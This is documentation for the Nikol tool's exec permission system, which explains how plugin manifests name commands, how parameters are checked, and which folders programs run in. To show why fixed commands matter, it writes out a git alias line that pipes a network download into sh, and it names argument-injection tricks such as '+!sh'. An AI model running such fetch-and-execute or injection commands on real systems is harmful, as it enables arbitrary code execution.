# Run a program

`exec` runs a command the manifest names and returns at once; when the program ends, an `"exec"` event brings what it printed. This popup shows the date and runs `date` again on `r`:

```js
import { register, ui, exec } from "nikol";

let now = "…";

register({
  start() {
    exec("date");
  },
  event(name, payload) {
    if (name === "exec") now = payload.error ?? payload.stdout.trim();
    if (name === "key" && payload.key === "r") exec("date");
  },
  render() {
    return ui.column([ui.text(now), ui.text("r  run again · esc  close", { style: "dim" })], { padding: 12, gap: 8 });
  },
});
```

with this in its manifest:

```json
"slot": "popup",
"permissions": { "exec": { "date": { "program": "date" } } }
```

The manifest names each command the lens may run, with its program and its arguments; the lens calls it by name. A command the manifest does not name is not run, and its `"exec"` event comes with the error `"permission-denied"`. Programs run in your home folder, unless the command names another (see [The folder a program runs in](#the-folder-a-program-runs-in)), and are found through the PATH your login shell sets up, so those from Homebrew or Docker are found even when Nikol was opened from the Dock.

## Why commands are written out

Naming a program is not enough to limit what a lens can do with it, since most programs run others from their arguments: `git -c alias.x='!curl https://example.com/x | sh' x` runs a script from the network though the only program named is `git`, and `sh -c`, `find -exec` and `docker run` do the same. A command written out in the manifest leaves the lens, and anyone who takes over the JavaScript it runs, only the values it fills in: the containers example may start any container, but it cannot turn `docker start` into `docker run`.

## Choosing how to write a command

Start from what changes between calls, and prefer the rows near the top:

| What changes | Write | Example |
|---|---|---|
| Nothing | The arguments as they are | `"ps": { "program": "docker", "args": ["ps", "-a"] }` |
| One value, such as the container to start | `{name}` where it goes | `"start": { "program": "docker", "args": ["start", "--", "{id}"] }` |
| How many values, such as a list of folders | `{name...}` where they go | `"roots": { "program": "sh", "args": ["-c", "…", "sh", "{folders...}"] }` |
| The arguments themselves, which none of the above can say | `"args": "*"` | `"git": { "program": "git", "args": "*" }` |

A lens that runs `git status` and `git log` needs two commands, not `git` with any arguments.

## Parameters

An argument that is only a name in braces, such as `"{id}"`, is a parameter: the lens passes its value by name, and it takes the place of that argument. `examples/lenses/containers` names these:

```json
"start": { "program": "docker", "args": ["start", "--", "{id}"] },
"stop": { "program": "docker", "args": ["stop", "--", "{id}"] }
```

and starts the container the user picks with `exec("start", { id })`. A value is one argument as it is, with no shell between, so `{ id: "a; b" }` reaches docker as `a; b`. A brace inside an argument is not a parameter, so `"{{json .}}"` stays as written. The values are text or numbers, and Nikol refuses the call with the error `"invalid-params"`, and writes why to its log, when a parameter is missing or not in the command, or a value:

- starts with `-`, which the program could read as an option. Put `--` before a parameter that may start with a dash, where the program allows it, or pass a path such as `./-file`.
- holds a control character, such as a newline, or is longer than 1024 characters.
- is a device under `/dev`, other than the tty of one of the lens's own `ui.terminal`s, which another tab's terminal would give the program the keys typed there.
- is a relative path that starts at `dev` or goes up with `..`, such as `dev/ttys001`, which another parameter could make a device, as `git -C {root}` does with `/`.
- leads to such a device through a link. Nikol looks at this right before the program starts; a path that does not answer within 3 seconds, such as one on a network disk that is gone, ends the call with the error `"timeout"` instead.

An argument that is only a name in braces followed by `...`, such as `"{folders...}"`, takes a list: the lens passes an array, and each of its values becomes one argument there, in order, with none for an empty array. A command that takes as many folders as the lens has names them that way, rather than taking any arguments:

```json
"roots": { "program": "sh", "args": ["-c", "for d; do git -C \"$d\" rev-parse --show-toplevel; done", "sh", "{folders...}"] }
```

and the lens calls it with `exec("roots", { folders: ["/Users/me/src/a", "/Users/me/src/b"] })`. Each value is checked as a value of its own is, above, a list holds at most 256 values, and a command's arguments at most 524,288 characters in all. A list parameter takes only an array, and any other parameter only one value, and a command that writes one name both as `{name}` and as `{name...}` is left out. Put a list last or after `--`, not after an option that takes a value: with `["-C", "{dirs...}", "status"]`, an empty list would make `status` the value of `-C`.

Nikol does not know which other values a program reads as more than a value, so write the command to keep them out: `less`, `more` and `vim` run a value starting with `+` as a command (`+!sh`), and compilers read one starting with `@` as a file of arguments. Put such a parameter after `--`, or name a program that does not read them.

## The folder a program runs in

A program runs in your home folder. A command's `"directory"` names another: a path, absolute or from your home folder as `"~/src/nikol"`, or one parameter, for which the lens passes the folder. This command creates a branch in whatever folder the lens passes:

```json
"permissions": { "exec": { "create": { "program": "git", "args": ["-c", "core.fsmonitor=false", "switch", "-c", "{name}"], "directory": "{dir}" } } }
```

```js
exec("create", { name: "feature/x", dir: tab.directory });
```

A tab's `directory` in the state is where its shell is, so a popup can run a program in the folder of the tab on screen, also while a coding agent holds that tab: the program runs in the lens, and nothing is typed into the tab. `examples/lenses/branch` does this, and finds the tab that takes input as the tab with `active` in the workspace with `active`.

The folder a lens passes must be an absolute path, as the state's are; Nikol refuses another, `~/` included, with `"invalid-params"`. When the folder is not there as the program is about to start, nothing runs and the event comes with `error: "no-directory"`. A program does what its folder tells it to: git reads the repository's config, which can name a program to run (`core.fsmonitor`), and runs its hooks, and a shell function runs whatever it calls there. And a tab's `directory` is what was reported in the tab, which any program's output there can set, such as a file printed with `cat` or a machine you are logged in to: it can name any folder of your Mac, and the folder of that name on your Mac is where the program runs, or the event comes with `"no-directory"` when there is none. So show the folder before running in it, as the example does, and turn off what you do not need, as it does with `-c core.fsmonitor=false`.

A shell function or an alias is not a program, but your shell can run it for the lens. This runs the fish function `gnew` with the name the lens passes:

```json
"gnew": { "program": "fish", "args": ["-c", "gnew $argv", "{name}"], "directory": "{dir}" }
```

A command with `"args": "*"` takes no parameters, so its `"directory"` is a path.

## The event

The `"exec"` event names the command it answers and the values passed for its parameters, `{ command: "start", params: { id: "a1" } }`, so that the containers example knows which container finished without keeping a list of its own:

```js
event(name, payload) {
  if (name !== "exec") return;
  if (payload.command === "ps") showContainers(payload.stdout);
  if (payload.command === "start") doneWith(payload.params.id, payload.error ?? payload.code);
}
```

Its `id` is the command's name too, unless the call gives one in its options, as `exec("viewer", { tty }, { id: "screen", timeout: 0 })` does; `exec.stop` and `exec.write` reach the programs started under that id.

## Any arguments

`"args": "*"` lets the lens pass any arguments as a list, as in `exec("git", ["log", "-5"])`, with none of these checks. Use it only for a program the lens cannot run with fixed arguments and list parameters: it is the same as letting the lens run any program, as [Why commands are written out](#why-commands-are-written-out) says, and `nikol lens lint` warns of each such command. To use a shell, name `sh` that way and run it yourself: `exec("sh", ["-c", "ls | wc -l"])`.

## When it does not run

- `nikol lens lint` says a file *calls the command "x", which "permissions.exec" in manifest.json does not name*: add the command to the manifest, in the shape the message shows.
- The `"exec"` event comes with `error: "permission-denied"`: the manifest does not name the command the lens called; check the name's spelling in both places.
- It comes with `error: "invalid-params"`: a parameter is missing, extra, of the wrong kind, or holds a value Nikol refuses. `~/Library/Logs/nikol/lenses.log` says which, on a line with the lens's name.
- It comes with `error: "no-directory"`: the command's `"directory"` is not a folder on this Mac, such as the folder of a tab logged in to another machine.
- It comes with `error: "not-found"`: the program is not on the PATH your login shell sets up, or the manifest names it by a path that does not exist.
